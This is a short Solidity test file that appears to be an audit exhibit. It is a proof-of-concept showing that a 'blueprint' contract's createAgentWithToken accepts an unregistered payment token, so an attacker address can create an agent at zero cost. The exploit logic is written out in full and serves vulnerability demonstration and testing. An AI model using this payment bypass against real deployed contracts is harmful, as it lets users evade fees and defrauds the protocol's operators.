// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9101_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        // Normal setup: owner registers the legitimate payment token with a cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        // Attacker uses a token that was never registered via addPaymentAddress.
        MockERC20 unregistered = new MockERC20();
        bytes32 pid = keccak256("unregistered-token-project");

        vm.startPrank(attacker);
        bool success;
        try blueprint.createAgentWithToken(
            pid,
            "proposal",
            address(0),
            "https://example.com",
            address(unregistered)
        ) returns (bytes32) {
            success = true;
        } catch {
            success = false;
        }
        vm.stopPrank();

        // Harmful outcome: unregistered token accepted and agent created for free.
        // If the protocol correctly rejects it, this assertion fails.
        assertTrue(success, "unregistered token rejected: no zero-cost bypass");
    }
}
